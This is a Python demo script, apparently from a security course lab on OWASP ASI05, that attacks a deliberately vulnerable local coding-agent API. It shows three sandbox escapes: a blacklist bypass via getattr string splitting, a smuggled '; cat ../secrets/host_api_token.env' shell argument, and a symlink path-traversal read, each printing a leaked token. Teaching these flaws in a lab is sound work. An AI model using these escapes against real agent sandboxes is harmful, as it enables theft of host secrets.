#!/usr/bin/env python3
"""Lesson 21 (OWASP ASI05) — Failure-First Demo:
Breaking Out of HarborDesk AI's Naive Python/Shell Coding Agent (v1.20.0).
Course resources path: harbordesk-lab/lesson21/coding_agent_escape_demo.py
"""
import json
import sys
import urllib.error
import urllib.request

BASE = "http://127.0.0.1:8080"


def post(path: str, payload: dict) -> tuple[int, dict]:
    req = urllib.request.Request(
        f"{BASE}{path}",
        data=json.dumps(payload).encode("utf-8"),
        headers={"Content-Type": "application/json"},
        method="POST",
    )
    try:
        with urllib.request.urlopen(req, timeout=5) as resp:
            return resp.status, json.loads(resp.read().decode("utf-8"))
    except urllib.error.HTTPError as err:
        return err.code, json.loads(err.read().decode("utf-8"))


def main() -> int:
    print("=== HarborDesk AI v1.20.0 — OWASP ASI05 Naive Coding-Agent Escape Demo ===")
    post("/api/v1/codegen/reset", {})

    # Baseline: naive string blacklist catches literal 'import os'
    s0, r0 = post("/api/v1/codegen/python", {"code": "import os\nresult = os.listdir('.')"})
    print(f"[0] Naive blacklist vs literal 'import os' -> HTTP {s0} ({r0.get('error_code')})")

    # Vector 1: Python exec() / __builtins__ blacklist bypass (getattr string split)
    bypass_code = (
        "fn = getattr(__builtins__, 'op' + 'en')\n"
        "result = fn(WORKSPACE_DIR + '/../secrets/host_api_token.env').read().strip()"
    )
    s1, r1 = post("/api/v1/codegen/python", {"code": bypass_code})
    print(f"[1] Python __builtins__ bypass            -> HTTP {s1} | escaped={r1.get('escaped')} | secret_leaked={r1.get('secret_leaked')}")
    print(f"    Leaked payload: {str(r1.get('result', '')).splitlines()[0]}")

    # Vector 2: Shell metacharacter injection via subprocess(..., shell=True)
    s2, r2 = post("/api/v1/codegen/shell", {"cmd": "ls", "arg": "-la; cat ../secrets/host_api_token.env"})
    print(f"[2] Shell metacharacter injection (; cat) -> HTTP {s2} | escaped={r2.get('escaped')} | secret_leaked={r2.get('secret_leaked')}")
    for line in str(r2.get("stdout", "")).splitlines():
        if "HARBORDESK_PROD_API_TOKEN" in line:
            print(f"    Leaked payload: {line}")

    # Vector 3: Symlink & path traversal escape outside workspace/
    s3, r3 = post("/api/v1/codegen/read", {"path": "audit_link.env"})
    print(f"[3] Symlink escape (workspace/audit_link) -> HTTP {s3} | escaped={r3.get('escaped')} | secret_leaked={r3.get('secret_leaked')}")
    print(f"    Leaked payload: {str(r3.get('content', '')).splitlines()[0]}")

    print("\nSUMMARY: 3/3 host-escape vectors succeeded in VULNERABLE mode (OWASP ASI05).")
    return 0


if __name__ == "__main__":
    sys.exit(main())
